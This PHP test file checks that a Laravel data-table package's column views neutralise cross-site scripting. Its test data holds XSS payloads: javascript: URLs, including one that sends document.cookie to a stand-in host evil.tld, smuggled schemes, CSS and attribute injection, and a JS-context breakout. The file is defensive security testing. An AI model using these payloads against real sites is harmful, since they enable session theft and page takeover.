<?php

declare(strict_types=1);

use Anil\DataTable\Columns\AvatarColumn;
use Anil\DataTable\Columns\BadgeColumn;
use Anil\DataTable\Columns\ColorColumn;
use Anil\DataTable\Columns\Column;
use Anil\DataTable\Columns\CountColumn;
use Anil\DataTable\Columns\IconColumn;
use Anil\DataTable\Columns\ImageColumn;
use Anil\DataTable\Columns\LinkColumn;
use Anil\DataTable\Columns\ProgressColumn;
use Anil\DataTable\Columns\TagsColumn;
use Anil\DataTable\Columns\TextColumn;
use Anil\DataTable\Columns\ToggleColumn;
use Anil\DataTable\Tests\Fixtures\Models\CastPost;
use Illuminate\Support\Facades\Storage;
use Illuminate\Support\Js;

/**
 * Attack-shaped tests for the column layer.
 *
 * Element text was already escaped and no column blade uses `{!! !!}`; every
 * hole was an *attribute* context, where e() (which escapes only & < > " ')
 * is not sufficient: it does not restrict a URL scheme, it does not escape `;`
 * or `:` inside a style attribute, and it does not stop whitespace from
 * injecting an extra CSS class.
 */
function dtRender(Column $column, mixed $value, mixed $row = null): string
{
    return (string) view($column->getView(), [
        'column' => $column,
        'row'    => $row ?? new CastPost,
        'value'  => $value,
    ])->render();
}

// ── element text (regression guard) ──────────────────────────────────────────

it('escapes markup in cell text', function (): void {
    $payload = '<script>alert(1)</script>';

    foreach ([TextColumn::make('t'), BadgeColumn::make('t')] as $column) {
        expect(dtRender($column, $payload))
            ->toContain('&lt;script&gt;')
            ->not->toContain('<script>');
    }

    expect(dtRender(TagsColumn::make('t'), [$payload]))
        ->toContain('&lt;script&gt;')
        ->not->toContain('<script>');
});

it('never emits unescaped output from a column view', function (): void {
    foreach (glob(__DIR__ . '/../../resources/views/columns/*.blade.php') ?: [] as $view) {
        expect(file_get_contents($view))->not->toContain('{!!');
    }
});

// ── javascript: URLs in href (A4-05, A8-09) ──────────────────────────────────

it('keeps a stored javascript: URL out of a link href', function (): void {
    $payload = "javascript:fetch('//evil.tld/?c='+document.cookie)";
    $row = ['title' => 'Acme', 'website' => $payload];

    $html = dtRender(LinkColumn::make('title')->hrefAttribute('website'), 'Acme', $row);

    expect($html)
        ->not->toContain('javascript:')
        ->not->toContain('href=')
        ->toContain('Acme');
});

it('keeps a javascript: URL out of every column that renders an href', function (): void {
    $payload = 'javascript:alert(document.domain)';
    $row = ['title' => 'Acme', 'website' => $payload];

    $rendered = [
        'link hrefAttribute' => dtRender(LinkColumn::make('title')->hrefAttribute('website'), 'Acme', $row),
        'link hrefUsing'     => dtRender(LinkColumn::make('title')->hrefUsing(fn (): string => $payload), 'Acme', $row),
        'link href'          => dtRender(LinkColumn::make('title')->href($payload), 'Acme', $row),
        'text urlUsing'      => dtRender(TextColumn::make('title')->urlUsing(fn (): string => $payload), 'Acme', $row),
        'text url'           => dtRender(TextColumn::make('title')->url($payload), 'Acme', $row),
        'count hrefUsing'    => dtRender(CountColumn::make('c')->hrefUsing(fn (): string => $payload), 3, $row),
    ];

    foreach ($rendered as $case => $html) {
        expect($html)->not->toContain('javascript')->and($case)->toBeString();
    }
});

it('keeps a data: URL and a control-character-smuggled scheme out of an href', function (string $payload): void {
    $html = dtRender(LinkColumn::make('title')->hrefUsing(fn (): string => $payload), 'Acme');

    expect($html)->not->toContain('href=');
})->with([
    'data html'   => ['data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg=='],
    'tab smuggle' => ["java\tscript:alert(1)"],
    'nul smuggle' => ["java\0script:alert(1)"],
    'newline'     => ["java\nscript:alert(1)"],
    'vbscript'    => ['vbscript:msgbox(1)'],
]);

it('still renders a legitimate link', function (): void {
    $html = dtRender(LinkColumn::make('title')->hrefAttribute('website'), 'Acme', [
        'title'   => 'Acme',
        'website' => 'https://example.test/a',
    ]);

    expect($html)->toContain('href="https://example.test/a"')->toContain('Acme');
});

it('keeps a javascript: value out of an image src', function (): void {
    Storage::fake('public');

    $html = dtRender(ImageColumn::make('photo'), 'javascript:alert(1)');

    expect($html)->not->toContain('javascript')->toContain('-');
});

// ── CSS injection into a style attribute (A4-06, A8-16) ──────────────────────

it('keeps a CSS-injection payload out of the swatch style attribute', function (): void {
    $payload = 'fff;position:fixed;top:0;left:0;width:100vw;height:100vh;z-index:99999;background-image:url(//evil.tld/x)';

    $html = dtRender(ColorColumn::make('brand'), $payload);

    expect($html)
        ->not->toContain('position:fixed')
        ->not->toContain('100vw')
        ->not->toContain('evil.tld')
        ->not->toContain('url(')
        ->not->toContain('style=')
        ->toContain('-');
});

it('renders exactly one background declaration for a real colour', function (): void {
    $html = dtRender(ColorColumn::make('brand'), '#aabbcc');
    preg_match('/style="([^"]*)"/', $html, $matches);

    expect($matches[1] ?? '')->toBe('width:20px;height:20px;background:#aabbcc;')
        ->and(substr_count($matches[1] ?? '', ':'))->toBe(3);
});

it('keeps a CSS-injection payload out of the avatar fallback style attribute', function (): void {
    $html = dtRender(
        AvatarColumn::make('title')->fallbackColor('red;position:fixed;top:0')->fallbackTextColor('x;y:z'),
        null,
        ['title' => 'Ada'],
    );

    expect($html)
        ->not->toContain('position:fixed')
        ->toContain('background:#6366f1')
        ->toContain('color:#ffffff');
});

// ── class-attribute injection (A4-09) ────────────────────────────────────────

it('refuses a colour token that would inject an extra CSS class', function (): void {
    $payload = 'secondary dt-hidden';

    expect(dtRender(BadgeColumn::make('t')->colorUsing(fn (): string => $payload), 'x'))
        ->toContain('dt-badge--secondary')
        ->not->toContain('dt-hidden')
        ->and(dtRender(TagsColumn::make('t')->colorUsing(fn (): string => $payload), ['a']))
        ->not->toContain('dt-hidden')
        ->and(dtRender(IconColumn::make('t')->colorUsing(fn (): string => $payload), 'x'))
        ->not->toContain('dt-hidden')
        ->and(dtRender(ProgressColumn::make('t')->colorUsing(fn (): string => $payload), 40))
        ->not->toContain('dt-hidden')
        ->and(dtRender(CountColumn::make('t')->colorUsing(fn (): string => $payload), 3))
        ->not->toContain('dt-hidden');
});

it('refuses an icon name that would inject an attribute', function (): void {
    $html = dtRender(IconColumn::make('t')->iconUsing(fn (): string => '" onload="alert(1)'), 'x');

    expect($html)->not->toContain('onload');
});

// ── JS context: the row key inside wire:click (A4-07, D7) ────────────────────

it('quotes a string primary key inside the toggle wire:click expression', function (): void {
    $key = "x');alert(document.domain);//";
    // Js::from() is Htmlable, so Blade emits the JS literal as-is; it is safe in
    // a double-quoted attribute because Js escapes " (and ' ) to \uXXXX.
    $expected = 'wire:click="toggleIsActive(' . Js::from($key)->toHtml() . ')"';

    $html = dtRender(ToggleColumn::make('is_active'), true, ['id' => $key]);

    expect($html)
        ->toContain($expected)
        ->toContain('\u0027')                 // the quote is JSON-escaped, not raw
        ->not->toContain('toggleIsActive(x');
});

it('quotes a UUID primary key so the expression is valid JS', function (): void {
    $uuid = '550e8400-e29b-41d4-a716-446655440000';
    $html = dtRender(ToggleColumn::make('is_active'), true, ['id' => $uuid]);

    // Unquoted, this was arithmetic over undefined identifiers: every toggle in
    // a UUID-keyed table died with a ReferenceError.
    expect($html)
        ->toContain('wire:click="toggleIsActive(' . Js::from($uuid)->toHtml() . ')"')
        ->not->toContain('toggleIsActive(' . $uuid . ')');
});

it('leaves an integer key as a bare JS number', function (): void {
    expect(dtRender(ToggleColumn::make('is_active'), true, ['id' => 7]))
        ->toContain('wire:click="toggleIsActive(7)"');
});

it('escapes a hostile value in the title, alt and aria attributes', function (): void {
    Storage::fake('public');
    $payload = '"><img src=x onerror=alert(1)>';

    $icon = dtRender(IconColumn::make('t'), $payload);
    $avatar = dtRender(AvatarColumn::make('t')->altFrom('t'), 'avatars/a.png', ['t' => $payload]);

    foreach ([$icon, $avatar] as $html) {
        // The payload survives only as inert text: no real tag, no attribute break.
        expect($html)
            ->not->toContain('<img src=x')
            ->not->toContain('" onerror')
            ->toContain('&lt;img');
    }
});
